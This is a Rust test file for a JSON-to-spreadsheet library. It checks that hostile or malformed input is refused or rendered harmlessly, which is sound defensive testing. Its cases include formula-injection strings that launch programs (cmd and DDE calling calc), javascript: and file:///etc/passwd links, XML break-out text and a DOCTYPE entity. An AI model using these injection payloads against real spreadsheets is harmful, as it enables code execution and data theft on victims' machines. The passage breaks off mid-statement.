//! Input that means harm, or is simply broken: every case ends in an error
//! or a file, never in a panic, a hang or an unbounded amount of work.

use std::time::{Duration, Instant};

use heseb::{Error, Limits};

fn problems(json: &str, limits: &Limits) -> String {
    match heseb::render(json, limits) {
        Ok(_) => panic!("expected problems"),
        Err(Error::Invalid(p)) => p
            .iter()
            .map(ToString::to_string)
            .collect::<Vec<_>>()
            .join("\n"),
        Err(e) => e.to_string(),
    }
}

fn sheet(body: &str) -> String {
    format!(r#"{{ "heseb": 1, "sheets": [{{ "name": "S", {body} }}] }}"#)
}

fn example(name: &str) -> String {
    let path = format!("{}/../../examples/{name}.json", env!("CARGO_MANIFEST_DIR"));
    std::fs::read_to_string(path).expect("an example")
}

#[test]
fn input_size_and_depth() {
    let small = Limits {
        input_bytes: 100,
        ..Limits::default()
    };
    let p = problems(
        &sheet(&format!(r#""rows": [["{}"]]"#, "x".repeat(200))),
        &small,
    );
    assert!(p.contains("the limit is 100"), "{p}");
    // What cannot be a workbook is passed over without being built.
    let deep = format!("{}1{}", "[".repeat(100_000), "]".repeat(100_000));
    let p = problems(&deep, &Limits::default());
    assert!(
        p.contains("expected a workbook object, found an array"),
        "{p}"
    );
    // Elsewhere deep nesting is refused by the JSON reader.
    let deep = format!(
        r#"{{ "heseb": 1, "sheets": [{{ "name": "S", "rows": {}1{} }}] }}"#,
        "[".repeat(100),
        "]".repeat(100)
    );
    let p = problems(&deep, &Limits::default());
    assert!(!p.is_empty());
    for bad in [
        "",
        "null",
        "[]",
        "{",
        "{}",
        r#"{"heseb":2,"sheets":[]}"#,
        r#"{"heseb":"1"}"#,
        r#"{"heseb":1}"#,
        r#"{"heseb":1,"sheets":[]}"#,
        r#"{"heseb":1,"sheets":{}}"#,
    ] {
        assert!(heseb::render(bad, &Limits::default()).is_err(), "{bad}");
    }
}

#[test]
fn counts_are_bounded() {
    let limits = Limits {
        cells: 1000,
        sheets: 3,
        merges: 2,
        tables: 1,
        charts: 1,
        names: 1,
        styles: 5,
        ..Limits::default()
    };
    let p = problems(&sheet(r#""cells": { "A1:Z1000": 1 }"#), &limits);
    assert!(p.contains("more than 1000 cells"), "{p}");
    let p = problems(&sheet(r#""cells": { "A1:J101": 1 }"#), &limits);
    assert!(p.contains("more than 1000 cells"), "{p}");
    // A range as large as a sheet is refused at once.
    let start = Instant::now();
    let p = problems(
        &sheet(r#""cells": { "A1:XFC1048575": { "formula": "=1" } }"#),
        &Limits::default(),
    );
    assert!(p.contains("cells"), "{p}");
    assert!(start.elapsed() < Duration::from_secs(2));
    let p = problems(
        &sheet(r#""cells": { "A:A": { "bold": true } }"#),
        &Limits::default(),
    );
    assert!(p.contains("whole rows and columns"), "{p}");
    let p = problems(
        r#"{ "heseb": 1, "sheets": [{ "name": "A" }, { "name": "B" }, { "name": "C" }, { "name": "D" }] }"#,
        &limits,
    );
    assert!(p.contains("up to 3 sheets"), "{p}");
    let p = problems(&sheet(r#""merge": ["A1:B1", "A2:B2", "A3:B3"]"#), &limits);
    assert!(p.contains("up to 2 merged ranges"), "{p}");
    let p = problems(
        &sheet(
            r#""tables": [{ "columns": ["a"], "rows": [[1]] }, { "at": "D1", "columns": ["a"], "rows": [[1]] }]"#,
        ),
        &limits,
    );
    assert!(p.contains("up to 1 tables"), "{p}");
    let p = problems(
        &sheet(
            r#""rows": [[1,2]], "charts": [{ "type": "pie", "series": [{ "values": "A1:B1" }] }, { "type": "pie", "series": [{ "values": "A1:B1" }] }]"#,
        ),
        &limits,
    );
    assert!(p.contains("up to 1 charts"), "{p}");
    let p = problems(
        r#"{ "heseb": 1, "names": { "A_": "1", "B_": "2" }, "sheets": [{ "name": "S" }] }"#,
        &limits,
    );
    assert!(p.contains("up to 1 names"), "{p}");
    let many: Vec<String> = (0..20)
        .map(|i| format!(r#"{{ "value": 1, "size": {} }}"#, 8 + i))
        .collect();
    let p = problems(
        &sheet(&format!(r#""rows": [[{}]]"#, many.join(","))),
        &limits,
    );
    assert!(p.contains("different looks"), "{p}");
}

#[test]
fn places_outside_the_sheet() {
    for body in [
        r#""at": "XFD1048576", "rows": [[1, 2], [3]]"#,
        r#""rows": [[{ "value": 1, "colspan": 4000000000 }]]"#,
        r#""rows": [[{ "value": 1, "rowspan": 4000000000 }]]"#,
        r#""at": "XFD1", "rows": [[{ "value": 1, "colspan": 2 }]]"#,
        r#""tables": [{ "at": "XFD1048576", "columns": ["a", "b"], "rows": [[1, 2]] }]"#,
        r#""cells": { "A1048576:A1048576": { "formula": "=A1048576+1" }, "B1048575:B1048576": { "formula": "=B1048576" } }"#,
        r#""cells": { "ZZZZ1": 1 }"#,
        r#""cells": { "A0": 1 }"#,
        r#""cells": { "A1048577": 1 }"#,
        r#""at": "nonsense""#,
        r#""columns": { "XFE": 10 }"#,
        r#""row_heights": { "0": 10 }"#,
        r#""row_heights": { "1:1048576": 10 }"#,
        r#""rows": [[1]], "charts": [{ "type": "column", "at": "A0", "series": [{ "values": "A1" }] }]"#,
    ] {
        assert!(
            heseb::render(&sheet(body), &Limits::default()).is_err(),
            "{body}"
        );
    }
}

#[test]
fn texts_with_teeth() {
    // Characters that mean something in XML arrive as they were written.
    let nasty = r#"<b>&amp; "quoted" 'single' ]]> <!-- --> &#0; </c><v>9</v>"#;
    let json = serde_json::json!({ "heseb": 1,
        "info": { "title": nasty, "author": [nasty], "custom": { "A<b>": nasty } },
        "sheets": [{ "name": "A&B <1>", "rows": [[nasty, { "value": "x", "note": nasty, "link": { "to": "https://example.org/?a=<1>&b=\"2\"", "tip": nasty } }]],
            "tables": [{ "at": "A3", "columns": ["a<b>&c", "d\"e"], "rows": [[nasty, 1]] }],
            "charts": [{ "type": "column", "title": nasty, "series": [{ "name": nasty, "values": "B4:B4" }] }] }] })
    .to_string();
    let r = heseb::render(&json, &Limits::default()).unwrap_or_else(|e| panic!("{e}"));
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(&r.xlsx)).unwrap();
    let mut all = String::new();
    for i in 0..zip.len() {
        use std::io::Read;
        let mut f = zip.by_index(i).unwrap();
        let mut s = String::new();
        f.read_to_string(&mut s).unwrap();
        // The text never ends an element early.
        assert!(!s.contains("</c><v>9</v>"), "{}", f.name().unwrap());
        assert!(!s.contains("<b>&amp;"), "{}", f.name().unwrap());
        all.push_str(&s);
    }
    assert!(all.contains("&lt;b&gt;&amp;amp; "));
    // Control characters a file cannot hold are left out, with a warning.
    let json = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S", "rows": [["a\u{0}b\u{1}c\u{b}d\u{ffff}e\tf\ng\r\nh"]] }] }).to_string();
    let r = heseb::render(&json, &Limits::default()).unwrap();
    assert_eq!(r.warnings.len(), 1);
    // Too long for a cell.
    let p = problems(
        &sheet(&format!(r#""rows": [["{}"]]"#, "x".repeat(32_768))),
        &Limits::default(),
    );
    assert!(p.contains("a cell holds 32767"), "{p}");
    let p = problems(
        &sheet(&format!(
            r#""rows": [[{{ "formula": "=1{}" }}]]"#,
            "+1".repeat(5000)
        )),
        &Limits::default(),
    );
    assert!(p.contains("up to 8192"), "{p}");
    let p = problems(
        &sheet(&format!(
            r#""rows": [[{{ "formula": "={}1{}" }}]]"#,
            "(".repeat(500),
            ")".repeat(500)
        )),
        &Limits::default(),
    );
    assert!(!p.is_empty());
}

#[test]
fn names_and_links_are_checked() {
    for name in [
        "",
        "a/b",
        "a\\b",
        "a?b",
        "a*b",
        "a:b",
        "a[b",
        "a]b",
        "'a",
        "a'",
        "History",
        "   ",
        "this name is far too long for a sheet tab",
        "a\nb",
    ] {
        let json = serde_json::json!({ "heseb": 1, "sheets": [{ "name": name }] }).to_string();
        assert!(
            heseb::render(&json, &Limits::default()).is_err(),
            "{name:?}"
        );
    }
    let json = r#"{ "heseb": 1, "sheets": [{ "name": "Data" }, { "name": "DATA" }] }"#;
    assert!(problems(json, &Limits::default()).contains("two sheets"));
    for name in [
        "A1",
        "R1C1",
        "1abc",
        "a b",
        "TRUE",
        "a-b",
        "R",
        "c",
        "XFD1048576",
    ] {
        let json =
            serde_json::json!({ "heseb": 1, "names": { name: "=1" }, "sheets": [{ "name": "S" }] })
                .to_string();
        assert!(
            heseb::render(&json, &Limits::default()).is_err(),
            "{name:?}"
        );
        let json = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S", "tables": [{ "name": name, "columns": ["a"], "rows": [[1]] }] }] }).to_string();
        assert!(
            heseb::render(&json, &Limits::default()).is_err(),
            "{name:?}"
        );
    }
    for link in [
        "javascript:alert(1)",
        "file:///etc/passwd",
        "\\\\server\\share\\x.exe",
        "ftp://example.org",
        "data:text/html,x",
        "https://",
        "https://exa mple.org",
        "vbscript:x",
        "#Nowhere!A1",
        "#",
        " ",
    ] {
        let json = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S", "rows": [[{ "value": "x", "link": link }]] }] }).to_string();
        assert!(
            heseb::render(&json, &Limits::default()).is_err(),
            "{link:?}"
        );
    }
    // Formulas cannot reach other files or programs.
    for f in [
        "=[other.xlsx]Sheet1!A1",
        "='C:\\\\x\\\\[b.xlsx]S'!A1",
        "=cmd|' /C calc'!A0",
        "=DDE(\\\"cmd\\\",\\\"/C calc\\\",\\\"x\\\")",
        "=WEBSERVICE(\\\"https://example.org\\\")",
        "=CALL(\\\"x\\\",\\\"y\\\")",
        "=RTD(\\\"a\\\",,\\\"b\\\")",
    ] {
        let p = heseb::render(
            &sheet(&format!(r#""rows": [[{{ "formula": "{f}" }}]]"#)),
            &Limits::default(),
        );
        match p {
            Err(_) => {}
            Ok(r) => assert!(!r.calculated, "{f} was calculated"),
        }
    }
}

#[test]
fn calculation_is_bounded() {
    let limits = Limits {
        calc_steps: 10_000,
        ..Limits::default()
    };
    let json = sheet(
        r#""rows": [[1]], "cells": { "B1:B5000": { "formula": "=SUM($A$1:A1)+ROW()" }, "C1": { "formula": "=SUM(SEQUENCE(1000,1000))" } }"#,
    );
    let start = Instant::now();
    let r = heseb::render(&json, &limits).unwrap_or_else(|e| panic!("{e}"));
    assert!(!r.calculated);
    assert!(
        r.warnings
            .iter()
            .any(|w| w.message.contains("stopped at its limit")),
        "{:?}",
        r.warnings
    );
    assert!(start.elapsed() < Duration::from_secs(20));
    // An array far too large is an error value, not an allocation.
    let json = sheet(
        r#""rows": [[{ "formula": "=SUM(SEQUENCE(1048576,16384))" }, { "formula": "=REPT(\"x\",32767)&REPT(\"y\",32767)" }]]"#,
    );
    let r = heseb::render(&json, &Limits::default()).unwrap_or_else(|e| panic!("{e}"));
    assert!(!r.warnings.is_empty());
}

/// A small generator of numbers: the same on every run.
struct Rng(u64);

impl Rng {
    fn next(&mut self) -> u64 {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        self.0
    }

    fn below(&mut self, n: usize) -> usize {
        (self.next() % n.max(1) as u64) as usize
    }
}

#[test]
fn broken_examples_never_panic() {
    let limits = Limits {
        cells: 20_000,
        calc_steps: 200_000,
        ..Limits::default()
    };
    let snippets: [&str; 24] = [
        "null",
        "[]",
        "{}",
        "\"\"",
        "-1",
        "1e308",
        "1e999",
        "4294967296",
        "\"A1:XFD1048576\"",
        "\"=A1\"",
        "true",
        "\"\\u0000\"",
        "[[[[[[]]]]]]",
        "\"#REF!\"",
        "{\"formula\":\"=A1:A9*B1:B9\"}",
        "\"'\"",
        "0",
        "\"Sales[#All]\"",
        "{\"colspan\":99999}",
        "\"=SUM(\"",
        "\"percent\"",
        "[1,2,3]",
        "{\"type\":\"pie\"}",
        "\"2026-02-30\"",
    ];
    let mut rng = Rng(0x9E37_79B9_7F4A_7C15);
    let mut rendered = 0;
    for name in ["budget", "invoices", "dashboard"] {
        let text = example(name);
        let bytes = text.as_bytes();
        for round in 0..400 {
            let mut out = bytes.to_vec();
            for _ in 0..=rng.below(3) {
                let at = rng.below(out.len());
                match round % 4 {
                    // Cut the input short.
                    0 => out.truncate(at),
                    // Change one byte.
                    1 => out[at] = (rng.next() % 128) as u8,
                    // Put a value where it does not belong.
                    2 => {
                        let s = snippets[rng.below(snippets.len())];
                        out.splice(at..at, s.bytes());
                    }
                    // Replace a whole JSON value with another.
                    _ => {
                        let s = snippets[rng.below(snippets.len())];
                        let end = (at + rng.below(40)).min(out.len());
                        out.splice(at..end, s.bytes());
                    }
                }
                if out.is_empty() {
                    break;
                }
            }
            let Ok(mutated) = String::from_utf8(out) else {
                continue;
            };
            if heseb::render(&mutated, &limits).is_ok() {
                rendered += 1;
            }
        }
    }
    // Some changes are harmless; most must be refused.
    assert!(rendered < 600, "{rendered} broken inputs were accepted");
}

#[test]
fn made_up_workbooks_never_panic() {
    // Workbooks put together from valid and invalid pieces.
    let cells = [
        "1",
        "\"a\"",
        "null",
        "true",
        "{\"formula\":\"=A1+1\"}",
        "{\"formula\":\"=SUM(A:A)\"}",
        "{\"formula\":\"=B2#\"}",
        "{\"formula\":\"=SEQUENCE(3,3)\"}",
        "{\"date\":\"2026-01-31\"}",
        "{\"date\":\"1899-01-01\"}",
        "{\"time\":\"25:00\"}",
        "{\"value\":1,\"colspan\":3}",
        "{\"value\":1,\"rowspan\":2,\"colspan\":2}",
        "{\"rich\":[]}",
        "{\"rich\":[\"a\",{\"text\":\"b\",\"size\":400}]}",
        "{\"error\":\"#N/A\"}",
        "{\"value\":\"x\",\"format\":\"[Red]0;;;@@@\"}",
        "{\"value\":2,\"format\":\"0.0\\\"\"}",
        "{\"formula\":\"=INDIRECT(\\\"A\\\"&ROW())\"}",
        "{\"formula\":\"=OFFSET(A1,-5,-5)\"}",
        "{\"formula\":\"=T1[@a]\"}",
        "{\"formula\":\"=LET(x,1,x+y)\"}",
        "{\"fill\":\"#zzz\"}",
        "{\"border\":\"wavy\"}",
        "{\"value\":1,\"rotate\":91}",
        "{\"value\":1,\"indent\":255}",
        "{\"link\":\"#S0!A1\",\"value\":1}",
        "{\"note\":\"\"}",
    ];
    let mut rng = Rng(42);
    let limits = Limits {
        cells: 5000,
        calc_steps: 100_000,
        ..Limits::default()
    };
    let mut written = 0;
    for _ in 0..600 {
        let mut sheets = Vec::new();
        for si in 0..=rng.below(2) {
            let mut rows = Vec::new();
            for _ in 0..rng.below(5) {
                let row: Vec<&str> = (0..rng.below(6))
                    .map(|_| cells[rng.below(cells.len())])
                    .collect();
                rows.push(format!("[{}]", row.join(",")));
            }
            let mut extra = String::new();
            if rng.below(3) == 0 {
                extra.push_str(&format!(
                    r#", "tables": [{{ "name": "T{si}", "at": "{}{}", "columns": ["a", {{ "name": "b", "formula": "=[@a]*2", "total": "sum" }}], "rows": [[{}], [{}]] }}]"#,
                    ["A", "C", "H"][rng.below(3)],
                    1 + rng.below(8),
                    cells[rng.below(cells.len())],
                    cells[rng.below(cells.len())]
                ));
            }
            if rng.below(3) == 0 {
                extra.push_str(&format!(
                    r#", "charts": [{{ "type": "{}", "data": "{}" }}]"#,
                    [
                        "column", "pie", "scatter", "bubble", "stock", "line", "nope"
                    ][rng.below(7)],
                    ["A1:C4", "A1", "T0", "T1[#All]", "S0!A1:B3", "Z:Z", "1:2"][rng.below(7)]
                ));
            }
            if rng.below(4) == 0 {
                extra.push_str(&format!(
                    r#", "merge": ["{}", "{}"]"#,
                    ["A1:B2", "B2:C3", "A1:A1", "D4:F4"][rng.below(4)],
                    ["A1:B2", "B2:C3", "E1:E3", "x"][rng.below(4)]
                ));
            }
            if rng.below(4) == 0 {
                extra.push_str(&format!(
                    r#", "cells": {{ "{}": {} }}"#,
                    ["A1", "B2:D9", "C3:C3", "A1:B60"][rng.below(4)],
                    cells[rng.below(cells.len())]
                ));
            }
            sheets.push(format!(
                r#"{{ "name": "S{si}", "rows": [{}]{extra} }}"#,
                rows.join(",")
            ));
        }
        let json = format!(
            r#"{{ "heseb": 1, "now": "2026-01-01", "sheets": [{}] }}"#,
            sheets.join(",")
        );
        if let Ok(r) = heseb::render(&json, &limits) {
            // What is written is a zip archive with a workbook in it.
            let zip = zip::ZipArchive::new(std::io::Cursor::new(&r.xlsx)).expect("a zip archive");
            assert!(
                zip.file_names()
                    .any(|n| n.is_ok_and(|n| n == "xl/workbook.xml"))
            );
            written += 1;
        }
    }
    // The pieces are mixed so that both ends are met: files and refusals.
    assert!(
        (20..580).contains(&written),
        "{written} of 600 were written"
    );
}

/// Small files that pass for pictures of each kind.
fn sample_pictures() -> Vec<Vec<u8>> {
    let png = heseb::files::base64(
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==",
    )
    .expect("base64");
    let mut gif = b"GIF89a".to_vec();
    gif.extend([0x20, 0x03, 0x58, 0x02]);
    gif.extend([0, 0, 0]);
    gif.extend([
        0x2c, 0, 0, 0, 0, 0x20, 0x03, 0x58, 0x02, 0, 2, 2, 0x44, 0x0a, 0, 0x3b,
    ]);
    let mut jpeg = vec![0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10];
    jpeg.extend(b"JFIF\0");
    jpeg.extend([1, 1, 1, 0x01, 0x2c, 0x01, 0x2c, 0, 0]);
    jpeg.extend([0xff, 0xc0, 0x00, 0x11, 8, 0x01, 0xe0, 0x02, 0x80, 3]);
    jpeg.resize(39, 0);
    jpeg.extend([0xff, 0xda, 0x00, 0x02, 0, 0, 0xff, 0xd9]);
    let mut bmp = b"BM".to_vec();
    bmp.resize(18, 0);
    bmp.extend(10i32.to_le_bytes());
    bmp.extend((-20i32).to_le_bytes());
    bmp.extend([1, 0, 24, 0]);
    bmp[10] = 54;
    bmp[14] = 40;
    bmp.resize(54 + 32 * 20, 0);
    vec![png, gif, jpeg, bmp]
}

#[test]
fn broken_pictures_never_panic() {
    let json = sheet(r#""images": [{ "src": "p", "at": "B2" }, { "src": "p", "width": 50 }]"#);
    let limits = Limits::default();
    let mut seed = 0x2545_f491_4f6c_dd1du64;
    let mut next = move || {
        seed ^= seed << 13;
        seed ^= seed >> 7;
        seed ^= seed << 17;
        seed
    };
    let mut written = 0;
    for sample in sample_pictures() {
        // The sample itself is good.
        let mut files = heseb::Files::new();
        assert!(files.insert("p", sample.clone()));
        heseb::render_with_files(&json, &files, &limits).unwrap_or_else(|e| panic!("{e}"));
        let mut cases: Vec<Vec<u8>> = (0..sample.len()).map(|n| sample[..n].to_vec()).collect();
        for i in 0..sample.len() {
            for flip in [0xff, 0x80, 0x01] {
                let mut m = sample.clone();
                m[i] ^= flip;
                cases.push(m);
            }
        }
        for _ in 0..400 {
            let mut m = sample.clone();
            for _ in 0..1 + next() % 4 {
                let at = (next() % m.len() as u64) as usize;
                m[at] = next() as u8;
            }
            if next() % 3 == 0 {
                m.truncate((next() % (m.len() as u64 + 1)) as usize);
            }
            cases.push(m);
        }
        for case in cases {
            let mut files = heseb::Files::new();
            files.insert("p", case);
            match heseb::render_with_files(&json, &files, &limits) {
                Ok(r) => {
                    assert!(r.xlsx.starts_with(b"PK"));
                    written += 1;
                }
                // The writer behind Heseb never has to turn down a picture
                // that Heseb's own check let through.
                Err(Error::Output(e)) => panic!("the writer refused a picture: {e}"),
                Err(_) => {}
            }
        }
    }
    assert!(written > 100, "{written}");
}

#[test]
fn pictures_and_text_boxes_are_bounded() {
    let few = Limits {
        drawings: 3,
        ..Limits::default()
    };
    let boxes = [r#"{ "text": "x" }"#; 4].join(",");
    let p = problems(&sheet(&format!(r#""text_boxes": [{boxes}]"#)), &few);
    assert!(
        p.contains("up to 3 pictures, text boxes, shapes, slicers and timelines"),
        "{p}"
    );

    let png = sample_pictures().remove(0);
    let small = Limits {
        picture_bytes: png.len() * 2,
        ..Limits::default()
    };
    let mut files = heseb::Files::new();
    files.insert("p", png);
    let three = sheet(r#""images": [{ "src": "p" }, { "src": "p" }, { "src": "p" }]"#);
    match heseb::render_with_files(&three, &files, &small) {
        Err(Error::Invalid(p)) => assert!(p[0].message.contains("bytes together"), "{p:?}"),
        other => panic!("{other:?}"),
    }

    for (body, want) in [
        (
            r#""text_boxes": [{ "text": "x", "width": 1e9 }]"#,
            "from 8 to 10000 pixels",
        ),
        (
            r#""text_boxes": [{ "text": "x", "height": -5 }]"#,
            "from 8 to 10000 pixels",
        ),
        (
            r#""text_boxes": [{ "text": "x", "size": 0 }]"#,
            "from 1 to 409 points",
        ),
        (
            r#""text_boxes": [{ "text": "x", "line_width": 1000 }]"#,
            "from 0.25 to 100 points",
        ),
        (
            r#""text_boxes": [{ "text": "x", "align": "justify" }]"#,
            "\"left\", \"center\" or \"right\"",
        ),
        (
            r#""text_boxes": [{ "text": "x", "fill": true }]"#,
            "a colour or false",
        ),
        (
            r#""text_boxes": [{ "text": "x", "at": "A0" }]"#,
            "is not a cell",
        ),
        (
            r#""text_boxes": [{ "text": "x", "colour": "red" }]"#,
            "colour",
        ),
        (r#""text_boxes": [{ "at": "A1" }]"#, "text"),
    ] {
        let p = problems(&sheet(body), &Limits::default());
        assert!(p.contains(want), "{body}: {p}");
    }
    // Text that tries to break out of the XML stays text.
    let r = heseb::render(
        &sheet(r#""text_boxes": [{ "text": "</a:t><evil/>\u0000\u0007 ]]>", "alt": "\"><x" }]"#),
        &Limits::default(),
    )
    .expect("a workbook");
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(&r.xlsx[..])).expect("zip");
    let mut d = String::new();
    std::io::Read::read_to_string(
        &mut zip.by_name("xl/drawings/drawing1.xml").expect("drawing"),
        &mut d,
    )
    .expect("text");
    assert!(!d.contains("<evil/>") && d.contains("&lt;evil/&gt;"), "{d}");
    assert!(!d.contains('\u{0}') && !d.contains('\u{7}'));
    assert!(d.contains("descr=\"&quot;&gt;&lt;x\""), "{d}");
}

#[test]
fn work_by_rows_is_bounded() {
    // A few bytes that ask for a height on every row of many sheets, or
    // for a filter over a million rows in many columns.
    let limits = Limits {
        cells: 200_000,
        ..Limits::default()
    };
    let start = Instant::now();
    let spans: Vec<String> = (0..50)
        .map(|i| format!(r#""{}:{}": 20"#, i * 10 + 1, i * 10 + 100_000))
        .collect();
    let p = problems(
        &sheet(&format!(r#""row_heights": {{ {} }}"#, spans.join(","))),
        &limits,
    );
    assert!(p.contains("touch more than 200000 rows"), "{p}");

    let columns: Vec<String> = (0..200)
        .map(|i| {
            let mut n = i;
            let mut name = String::new();
            loop {
                name.insert(0, (b'A' + (n % 26) as u8) as char);
                if n < 26 {
                    break;
                }
                n = n / 26 - 1;
            }
            format!(r#""{name}": {{ "when": "blank" }}"#)
        })
        .collect();
    let p = problems(
        &sheet(&format!(
            r#""cells": {{ "A1": "h", "A1048576": 1 }}, "filter": {{ "range": "A1:GR1048576", "columns": {{ {} }} }}"#,
            columns.join(",")
        )),
        &limits,
    );
    assert!(p.contains("touch more than 200000 rows"), "{p}");
    assert!(
        start.elapsed() < Duration::from_secs(20),
        "{:?}",
        start.elapsed()
    );

    // A filter far beyond the content is fine and quick: rows without
    // content are not walked.
    let r = heseb::render(
        &sheet(r#""rows": [["h"], [1], [2]], "filter": { "range": "A1:A1048576", "columns": { "h": { "when": ">", "value": 1 } } }"#),
        &Limits::default(),
    )
    .expect("a workbook");
    assert_eq!(r.warnings.len(), 1, "{:?}", r.warnings);
    assert!(
        r.warnings[0]
            .message
            .contains("empty rows below are not hidden")
    );
}

#[test]
fn pivot_tables_are_bounded() {
    let few = Limits {
        pivots: 2,
        ..Limits::default()
    };
    let pivot = r#"{ "source": "A1:B3", "at": "D1", "rows": ["a"], "values": ["b"] }"#;
    let body = format!(
        r#""rows": [["a", "b"], ["x", 1], ["y", 2]], "pivots": [{pivot}, {pivot}, {pivot}]"#
    );
    let p = problems(&sheet(&body), &few);
    assert!(p.contains("up to 2 pivot tables"), "{p}");
    // A source of a million rows with content only at its ends is walked
    // within the budget for rows, or turned down.
    let small = Limits {
        cells: 10_000,
        ..Limits::default()
    };
    let start = Instant::now();
    let p = problems(
        &sheet(
            r#""cells": { "A1": "a", "B1": "b", "A1048576": "z", "B1048576": 1 },
               "pivots": [{ "source": "A1:B1048576", "at": "D1", "rows": ["a"], "values": ["b"] }]"#,
        ),
        &small,
    );
    assert!(p.contains("touch more than 10000 rows"), "{p}");
    assert!(start.elapsed() < Duration::from_secs(10));
    // Groups by small steps count as rows, and have a bound of their own.
    let start = Instant::now();
    let grouped =
        r#"{ "source": "A1:B3", "rows": [{ "field": "a", "by": 0.001 }], "values": ["b"] }"#;
    let many: Vec<String> = (0..20)
        .map(|i| {
            grouped.replace(
                "\"rows\"",
                &format!("\"at\": \"D{}\", \"rows\"", 1 + i * 20_000),
            )
        })
        .collect();
    let p = problems(
        &sheet(&format!(
            r#""rows": [["a", "b"], [0, 1], [9.99, 2]], "pivots": [{}]"#,
            many.join(", ")
        )),
        &small,
    );
    assert!(p.contains("touch more than 10000 rows"), "{p}");
    let p = problems(
        &sheet(
            r#""rows": [["a", "b"], [0, 1], [99, 2]],
            "pivots": [{ "source": "A1:B3", "rows": [{ "field": "a", "by": 0.001 }], "values": ["b"] }]"#,
        ),
        &Limits::default(),
    );
    assert!(p.contains("more than 10000 groups"), "{p}");
    // Calculated fields: how many, how long, and a chain where each reads
    // the one before twice, which is worked out once per field.
    let calc = |calculated: &str| {
        sheet(&format!(
            r#""rows": [["a", "b"], ["x", 1], ["y", 2]],
            "pivots": [{{ "source": "A1:B3", "at": "D1", "rows": ["a"], "values": ["c63"], "calculated": {{ {calculated} }} }}]"#
        ))
    };
    let many: Vec<String> = (0..65).map(|i| format!(r#""c{i}": "=b""#)).collect();
    let p = problems(&calc(&many.join(", ")), &Limits::default());
    assert!(p.contains("up to 64 calculated fields"), "{p}");
    let long = format!(r#""c63": "={}b""#, "b+".repeat(5_000));
    let p = problems(&calc(&long), &Limits::default());
    assert!(p.contains("1 to 8192 bytes"), "{p}");
    let mut chain = vec![r#""c0": "=b""#.to_owned()];
    chain.extend((1..64).map(|i| format!(r#""c{i}": "='c{}'+'c{}'""#, i - 1, i - 1)));
    let r = heseb::render(&calc(&chain.join(", ")), &Limits::default());
    assert!(r.is_ok(), "{:?}", r.err());
    assert!(start.elapsed() < Duration::from_secs(10));
    // Texts in the places of a pivot table stay texts.
    let r = heseb::render(
        &sheet(
            r#""rows": [["<a&\"'>", "b]]>"], ["x", 1]],
               "pivots": [{ "source": "A1:B2", "at": "D1", "rows": ["<a&\"'>"],
                            "values": [{ "field": "b]]>", "name": "</dataField><x a=\"" }] }]"#,
        ),
        &Limits::default(),
    )
    .expect("a workbook");
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(&r.xlsx[..])).expect("zip");
    for part in [
        "xl/pivotTables/pivotTable1.xml",
        "xl/pivotCache/pivotCacheDefinition1.xml",
    ] {
        let mut text = String::new();
        std::io::Read::read_to_string(&mut zip.by_name(part).expect("part"), &mut text)
            .expect("text");
        assert!(!text.contains("<x a=") && !text.contains("<a&"), "{text}");
        assert!(text.contains("&lt;"), "{text}");
    }
}

mod fixture;

use fixture::{CT_BOOK, SHEET1, excel_parts, unzip, zip_of};
use heseb::book::{Book, ReadLimits};
use heseb::edit::{edit, inspect};

const CHANGES: &str = r#"{
  "heseb": 1,
  "cells": { "Invoice": { "B1": { "date": "2026-12-18" }, "B3": 20, "C4": { "formula": "=C3*10" }, "D3": 7, "J9:K12": "x" } },
  "names": { "TaxRate": 0.07 }
}"#;

/// A workbook whose first sheet is `sheet`.
fn with_sheet(sheet: &str) -> Vec<u8> {
    zip_of(&excel_parts(CT_BOOK, sheet))
}

fn refused(file: &[u8], want: &str) {
    match edit(file, CHANGES, &Limits::default()) {
        Err(heseb::Error::Input(e)) => assert!(e.contains(want), "expected {want}, got {e}"),
        Err(heseb::Error::Invalid(p)) => {
            let all: String = p.iter().map(|p| format!("{p}\n")).collect();
            assert!(all.contains(want), "expected {want}, got {all}");
        }
        other => panic!("expected a refusal with {want}, got {other:?}"),
    }
}

#[test]
fn existing_workbooks_that_are_broken() {
    refused(b"", "");
    refused(b"PK\x03\x04 and then nothing", "");
    refused(&zip_of(&[("a.txt".into(), b"hello".to_vec())]), "");
    // A document type is where XML attacks begin.
    refused(
        &with_sheet(&SHEET1.replacen(
            "<worksheet",
            "<!DOCTYPE x [<!ENTITY a \"aaaa\">]><worksheet",
            1,
        )),
        "",
    );
    // Rows out of order cannot be changed in place.
    let a = SHEET1.find("<row r=\"12\"").expect("a row");
    let b = SHEET1.find("<row r=\"13\"").expect("a row");
    let end = SHEET1.find("</sheetData>").expect("the end");
    let swapped = format!(
        "{}{}{}{}",
        &SHEET1[..a],
        &SHEET1[b..end],
        &SHEET1[a..b],
        &SHEET1[end..]
    );
    refused(&with_sheet(&swapped), "rising order");
    refused(
        &with_sheet(&SHEET1.replacen("<row r=\"2\"", "<row r=\"99999999\"", 1)),
        "",
    );
    refused(
        &with_sheet(&SHEET1.replacen("<c r=\"B2\"", "<c r=\"ZZZZZ2\"", 1)),
        "",
    );
    refused(&with_sheet(&SHEET1.replace("</sheetData>", "")), "");
    refused(&with_sheet(&SHEET1[..SHEET1.len() / 2]), "");
    // Bytes that are not text.
    let mut parts = excel_parts(CT_BOOK, SHEET1);
    parts[4].1 = vec![0xff, 0xfe, 0x00, 0x3c];
    refused(&zip_of(&parts), "");
}

#[test]
fn existing_workbooks_with_traps() {
    let limits = Limits::default();
    // An array formula said to fill the whole sheet is not followed cell
    // by cell, and its cells cannot be changed.
    let wide = SHEET1.replacen(
        "<c r=\"D6\" s=\"1\"><f>SUM(D3:D5)</f>",
        "<c r=\"D6\" s=\"1\"><f t=\"array\" ref=\"A1:XFD1048576\">SUM(D3:D5)</f>",
        1,
    );
    let start = std::time::Instant::now();
    refused(&with_sheet(&wide), "too many for Heseb to change");
    let ok = edit(
